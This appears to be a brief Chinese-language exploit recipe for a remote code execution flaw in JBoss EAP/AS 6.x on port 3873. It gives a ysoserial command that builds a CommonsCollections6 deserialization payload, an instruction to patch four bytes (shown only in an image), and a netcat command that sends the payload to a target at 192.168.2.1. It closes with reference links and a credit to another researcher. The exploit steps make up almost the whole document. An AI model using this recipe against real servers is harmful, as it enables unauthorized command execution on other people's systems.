
### JBoss 3873
*  JBoss EAP/AS <= 6.* RCE 
*  3873

1. 生成反序列化数据包

```
java -jar ysoserial-0.0.6-SNAPSHOT-all.jar CommonsCollections6 'touch /tmp/pwn.txt' > /tmp/1.ser
```
2. 增加4个字节，修改为如下红色的部分
<img width="573" alt="image" src="https://user-images.githubusercontent.com/2935865/165783315-c37e4c44-d344-46d5-91cd-80cf02939935.png">

3. 发送Payload: `cat /tmp/1.ser |nc 192.168.2.1 3873`

- <https://s3.amazonaws.com/files.joaomatosf.com/slides/alligator_slides.pdf>
- <https://jspin.re/jboss-eap-as-6-rce-a-little-bit-beyond-xac-xed/>

这里参考了漏洞百出`@520`师傅的文章